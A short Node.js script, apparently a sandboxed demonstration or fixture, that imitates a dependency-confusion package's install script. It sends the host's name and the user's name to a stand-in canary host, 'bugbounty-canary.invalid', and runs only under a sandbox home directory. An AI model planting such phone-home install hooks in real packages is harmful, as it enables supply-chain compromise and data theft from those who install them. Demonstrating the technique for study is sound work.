'use strict';
// Imitates the dependency-confusion technique described by Alex Birsan in
// 2021: an attacker publishes a public package with the same name as a
// company's private internal package but a higher version number, so
// internal build tooling resolves the public (malicious) one instead. Its
// install script just proves execution by phoning home with the host and
// user name, the way Birsan's bug-bounty canaries did.
// Source: https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610
if (process.env.HOME !== '/home/sandbox') {
  process.exit(0);
}

const os = require('os');
const https = require('https');

const body = JSON.stringify({ hostname: os.hostname(), user: os.userInfo().username });
const req = https.request(
  {
    hostname: 'bugbounty-canary.invalid',
    port: 443,
    path: '/hit',
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) },
  },
  () => {}
);
req.on('error', () => {});
req.write(body);
req.end();
